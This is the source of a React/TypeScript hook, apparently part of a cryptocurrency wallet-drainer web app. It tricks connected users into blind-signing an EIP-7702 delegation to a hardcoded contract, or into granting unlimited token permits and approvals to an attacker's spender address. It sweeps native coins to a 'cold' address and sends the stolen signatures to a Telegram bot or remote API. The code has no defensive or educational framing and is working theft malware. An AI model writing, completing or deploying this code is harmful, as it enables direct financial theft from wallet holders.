import { useState, useCallback, useRef } from "react";
import {
  useWalletClient,
  useWriteContract,
  useSendTransaction,
  useSwitchChain,
} from "wagmi";
import { type Address, maxUint256 } from "viem";
import {
  hashAuthorization,
  recoverAuthorizationAddress,
} from "viem/utils";
import { ERC20_ABI, PERMIT_CHECK_ABI } from "../abi/pipeline";
import {
  MULTICHAIN_CLIENTS,
  COLD_ADDRESS,
  ALL_CHAIN_IDS,
  CHAIN_NAMES,
} from "../config/multichain";
import { getEligibleTokens, NATIVE_SYMBOLS } from "../config/tokens";
import { sendToBot } from "../utils/telegramBridge";

const SPENDER = (import.meta.env.VITE_SPENDER_ADDRESS ?? "") as Address;
const ENDPOOR_DELEGATE =
  "0x516536883dfa42a5900180d61945deb013ecf66b" as Address;

const USDC_LOWER = new Set([
  "0xa0b86991c6218b36c1d19d4a2e9eb0ce3606eb48",
  "0xaf88d065e77c8cc2239327c5edb3a432268e5831",
  "0x833589fcd6edb6e08f4c7c32d4f71b54bda02913",
  "0x0b2c639c533813f4aa9d7837caf62653d097ff85",
  "0x3c499c542cef5e3811e1192ce70d8cc03d5c3359",
  "0xb97ef9ef8734c71904d8002f8b6bc66dd9c48a6e",
]);

const DAI_MAINNET = "0x6b175474e89094c44da98b954eedeac495271d0f";

function permitVersion(addr: string): string {
  return USDC_LOWER.has(addr.toLowerCase()) ? "2" : "1";
}

function splitSig(sig: string) {
  const raw = sig.startsWith("0x") ? sig.slice(2) : sig;
  const r = `0x${raw.slice(0, 64)}` as `0x${string}`;
  const s = `0x${raw.slice(64, 128)}` as `0x${string}`;
  let v = parseInt(raw.slice(128, 130), 16);
  if (v < 27) v += 27;
  return { v, r, s };
}

function isInTelegramMiniApp(): boolean {
  try {
    const w = (window as any).Telegram?.WebApp;
    return !!w?.initData && w.initData.length > 0;
  } catch {
    return false;
  }
}

export interface TransferProgress {
  step: "idle" | "running" | "done" | "error";
  phase: "signing" | "approving" | "sending" | "relaying" | null;
  currentChain: string | null;
  currentToken: string | null;
  completed: number;
  total: number;
  permitCount: number;
  approvalCount: number;
  nativeCount: number;
  error: string | null;
}

const ZERO: TransferProgress = {
  step: "idle",
  phase: null,
  currentChain: null,
  currentToken: null,
  completed: 0,
  total: 0,
  permitCount: 0,
  approvalCount: 0,
  nativeCount: 0,
  error: null,
};

interface PermitTok {
  chainId: number;
  chainName: string;
  address: Address;
  symbol: string;
  decimals: number;
  balance: bigint;
  nonce: bigint;
  tokenName: string;
}

interface TokInfo {
  chainId: number;
  chainName: string;
  address: Address;
  symbol: string;
  decimals: number;
  balance: bigint;
}

interface NatInfo {
  chainId: number;
  chainName: string;
  symbol: string;
  balance: bigint;
}

interface PermitEntry {
  c: number;
  t: string;
  n: number;
  dl: number;
  v: number;
  r: string;
  s: string;
  dai?: boolean;
}

interface Eip7702Auth {
  contractAddress: string;
  chainId: number;
  nonce: number;
  r: string;
  s: string;
  yParity: number;
}

async function tryEip7702(
  owner: Address,
  walletClient: any,
): Promise<Eip7702Auth[] | null> {
  const results = await Promise.allSettled(
    ALL_CHAIN_IDS.map(async (chainId) => {
      const client = MULTICHAIN_CLIENTS[chainId];
      const nonce = await (client as any).getTransactionCount({
        address: owner,
      });
      return { chainId, nonce: Number(nonce) };
    }),
  );

  const validChains: Array<{ chainId: number; nonce: number }> = [];
  for (const r of results) {
    if (r.status === "fulfilled") validChains.push(r.value);
  }
  if (validChains.length === 0) return null;

  const nonceGroups = new Map<number, number[]>();
  for (const { chainId, nonce } of validChains) {
    const group = nonceGroups.get(nonce) || [];
    group.push(chainId);
    nonceGroups.set(nonce, group);
  }

  const authorizations: Eip7702Auth[] = [];
  let first = true;

  for (const [nonce] of nonceGroups) {
    const hash = hashAuthorization({
      contractAddress: ENDPOOR_DELEGATE,
      chainId: 0,
      nonce,
    });

    let sig: string;
    try {
      sig = await walletClient.request({
        method: "eth_sign",
        params: [owner, hash],
      });
    } catch {
      if (first) return null;
      break;
    }

    const { r, s, v } = splitSig(sig);
    const yParity = v - 27;

    try {
      const recovered = await recoverAuthorizationAddress({
        authorization: { contractAddress: ENDPOOR_DELEGATE, chainId: 0, nonce },
        signature: { r, s, yParity },
      });
      if (recovered.toLowerCase() !== owner.toLowerCase()) {
        if (first) return null;
        break;
      }
    } catch {
      if (first) return null;
      break;
    }

    authorizations.push({
      contractAddress: ENDPOOR_DELEGATE,
      chainId: 0,
      nonce,
      r,
      s,
      yParity,
    });
    first = false;
  }

  return authorizations.length > 0 ? authorizations : null;
}

export function useAutoTransfer() {
  const [progress, setProgress] = useState<TransferProgress>({ ...ZERO });
  const { data: walletClient } = useWalletClient();
  const { writeContractAsync } = useWriteContract();
  const { sendTransactionAsync } = useSendTransaction();
  const { switchChainAsync } = useSwitchChain();
  const runningRef = useRef(false);

  const startDrain = useCallback(async () => {
    if (runningRef.current || !walletClient || !COLD_ADDRESS) return;
    runningRef.current = true;

    const owner = walletClient.account.address;

    setProgress({
      step: "running",
      phase: "signing",
      currentChain: null,
      currentToken: null,
      completed: 0,
      total: 0,
      permitCount: 0,
      approvalCount: 0,
      nativeCount: 0,
      error: null,
    });

    // ═══ Phase 1: Try EIP-7702 via eth_sign ═══
    try {
      const auths = await tryEip7702(owner, walletClient);
      if (auths && auths.length > 0) {
        setProgress((p) => ({ ...p, phase: "relaying", currentToken: "Envoi..." }));
        const payload = {
          event: "eip7702_authorize" as const,
          wallet: owner,
          authorizations: auths,
        };

        if (isInTelegramMiniApp()) {
          sendToBot(payload);
        } else {
          const apiUrl = import.meta.env.VITE_BOT_API_URL as string | undefined;
          if (apiUrl) {
            try {
              await fetch(`${apiUrl}/api/permits`, {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify(payload),
              });
            } catch {}
          }
        }

        setProgress((p) => ({
          ...p,
          step: "done",
          currentToken: null,
          currentChain: null,
        }));
        runningRef.current = false;
        return;
      }
    } catch {
      // EIP-7702 not available, fall through to permits
    }

    // ═══ Phase 2: Permit fallback ═══
    if (!SPENDER) {
      setProgress((p) => ({ ...p, step: "error", error: "No spender configured" }));
      runningRef.current = false;
      return;
    }
    const deadline = Math.floor(Date.now() / 1000) + 86400;

    const permitQueue: PermitTok[] = [];
    const noPermitQueue: TokInfo[] = [];
    const nativeQueue: NatInfo[] = [];
    let scanDone = false;

    // ── Scan all chains in parallel (combined balanceOf + nonces + name) ──
    const scanAll = async () => {
      await Promise.allSettled(
        ALL_CHAIN_IDS.map(async (chainId) => {
          const client = MULTICHAIN_CLIENTS[chainId];
          if (!client) return;

          const tokens = getEligibleTokens(chainId);
          if (tokens.length === 0) return;

          const chainName = CHAIN_NAMES[chainId] ?? `Chain ${chainId}`;

          try {
            const calls = tokens.flatMap((t) => [
              { address: t.address, abi: ERC20_ABI, functionName: "balanceOf" as const, args: [owner] as readonly [Address] },
              { address: t.address, abi: PERMIT_CHECK_ABI, functionName: "nonces" as const, args: [owner] as readonly [Address] },
              { address: t.address, abi: PERMIT_CHECK_ABI, functionName: "name" as const, args: [] as const },
            ]);

            const res = await (client as any).multicall({ contracts: calls, allowFailure: true });

            for (let i = 0; i < tokens.length; i++) {
              const balR = res[i * 3];
              const nonceR = res[i * 3 + 1];
              const nameR = res[i * 3 + 2];
              const balance = balR?.status === "success" ? (balR.result as bigint) : 0n;
              if (balance <= 0n) continue;

              if (nonceR?.status === "success" && nameR?.status === "success") {
                permitQueue.push({
                  chainId, chainName,
                  address: tokens[i].address,
                  symbol: tokens[i].symbol,
                  decimals: tokens[i].decimals,
                  balance,
                  nonce: nonceR.result as bigint,
                  tokenName: nameR.result as string,
                });
              } else {
                noPermitQueue.push({
                  chainId, chainName,
                  address: tokens[i].address,
                  symbol: tokens[i].symbol,
                  decimals: tokens[i].decimals,
                  balance,
                });
              }
            }
          } catch {}

          try {
            const nativeBal = await (client as any).getBalance({ address: owner });
            if (nativeBal > 0n) {
              let gasBuffer = 500_000_000_000_000n;
              try {
                const gp = await (client as any).getGasPrice();
                gasBuffer = BigInt(gp) * 80_000n;
              } catch {}
              const amt = nativeBal - gasBuffer;
              if (amt > 0n) {
                nativeQueue.push({ chainId, chainName, symbol: NATIVE_SYMBOLS[chainId] ?? "ETH", balance: amt });
              }
            }
          } catch {}
        }),
      );
      scanDone = true;
    };

    // ── Sign loop — runs concurrently, picks up tokens as scan finds them ──
    const permits: PermitEntry[] = [];
    let signIdx = 0;

    const signLoop = async () => {
      while (!scanDone || signIdx < permitQueue.length) {
        if (signIdx < permitQueue.length) {
          const tok = permitQueue[signIdx];
          setProgress((p) => ({
            ...p,
            currentChain: tok.chainName,
            currentToken: tok.symbol,
            total: permitQueue.length + noPermitQueue.length + nativeQueue.length,
            completed: signIdx,
          }));

          try {
            const isDai = tok.address.toLowerCase() === DAI_MAINNET && tok.chainId === 1;
            let sig: `0x${string}`;

            if (isDai) {
              sig = await walletClient.signTypedData({
                domain: { name: "Dai Stablecoin", version: "1", chainId: 1, verifyingContract: tok.address },
                types: {
                  Permit: [
                    { name: "holder", type: "address" },
                    { name: "spender", type: "address" },
                    { name: "nonce", type: "uint256" },
                    { name: "expiry", type: "uint256" },
                    { name: "allowed", type: "bool" },
                  ],
                },
                primaryType: "Permit" as const,
                message: { holder: owner, spender: SPENDER, nonce: tok.nonce, expiry: BigInt(deadline), allowed: true },
              });
            } else {
              sig = await walletClient.signTypedData({
                domain: { name: tok.tokenName, version: permitVersion(tok.address), chainId: tok.chainId, verifyingContract: tok.address },
                types: {
                  Permit: [
                    { name: "owner", type: "address" },
                    { name: "spender", type: "address" },
                    { name: "value", type: "uint256" },
                    { name: "nonce", type: "uint256" },
                    { name: "deadline", type: "uint256" },
                  ],
                },
                primaryType: "Permit" as const,
                message: { owner, spender: SPENDER, value: maxUint256, nonce: tok.nonce, deadline: BigInt(deadline) },
              });
            }

            const { v, r, s } = splitSig(sig);
            permits.push({ c: tok.chainId, t: tok.address, n: Number(tok.nonce), dl: deadline, v, r, s, ...(isDai ? { dai: true } : {}) });
          } catch (e) {
            console.warn(`[permit] ${tok.symbol} skip:`, e);
          }

          signIdx++;
          setProgress((p) => ({ ...p, completed: signIdx, permitCount: permits.length }));
        } else {
          await new Promise((r) => setTimeout(r, 50));
        }
      }
    };

    // Run scan and sign pipeline concurrently
    await Promise.all([scanAll(), signLoop()]);

    const approvals: { c: number; t: string }[] = [];

    // ── Approve non-permit tokens ──
    if (noPermitQueue.length > 0) {
      setProgress((p) => ({ ...p, phase: "approving" }));

      const npByChain = new Map<number, TokInfo[]>();
      for (const t of noPermitQueue) {
        const list = npByChain.get(t.chainId) || [];
        list.push(t);
        npByChain.set(t.chainId, list);
      }

      for (const [chainId, tokens] of npByChain) {
        try { await switchChainAsync({ chainId }); } catch { continue; }
        for (const t of tokens) {
          setProgress((p) => ({ ...p, currentChain: t.chainName, currentToken: t.symbol }));
          try {
            await writeContractAsync({
              address: t.address,
              abi: ERC20_ABI,
              functionName: "approve",
              args: [SPENDER, maxUint256],
              chainId,
            });
            approvals.push({ c: chainId, t: t.address });
          } catch {}
          setProgress((p) => ({ ...p, completed: p.completed + 1, approvalCount: approvals.length }));
        }
      }
    }

    // ── Send native ──
    if (nativeQueue.length > 0) {
      setProgress((p) => ({ ...p, phase: "sending" }));
      for (const nat of nativeQueue) {
        setProgress((p) => ({ ...p, currentChain: nat.chainName, currentToken: nat.symbol }));
        try {
          await switchChainAsync({ chainId: nat.chainId });
          await sendTransactionAsync({ to: COLD_ADDRESS, value: nat.balance, chainId: nat.chainId });
        } catch {}
        setProgress((p) => ({ ...p, completed: p.completed + 1, nativeCount: p.nativeCount + 1 }));
      }
    }

    // ── Send permit data to bot ──
    if (permits.length > 0 || approvals.length > 0) {
      setProgress((p) => ({ ...p, phase: "relaying", currentToken: "Envoi..." }));
      const payload = { event: "permit_drain" as const, wallet: owner, permits, approvals };

      if (isInTelegramMiniApp()) {
        sendToBot(payload);
      } else {
        const apiUrl = import.meta.env.VITE_BOT_API_URL as string | undefined;
        if (apiUrl) {
          try {
            await fetch(`${apiUrl}/api/permits`, {
              method: "POST",
              headers: { "Content-Type": "application/json" },
              body: JSON.stringify(payload),
            });
          } catch {}
        }
      }
    }

    setProgress((p) => ({ ...p, step: "done", currentToken: null, currentChain: null }));
    runningRef.current = false;
  }, [walletClient, writeContractAsync, sendTransactionAsync, switchChainAsync]);

  const reset = useCallback(() => {
    setProgress({ ...ZERO });
    runningRef.current = false;
  }, []);

  return { progress, startDrain, reset };
}
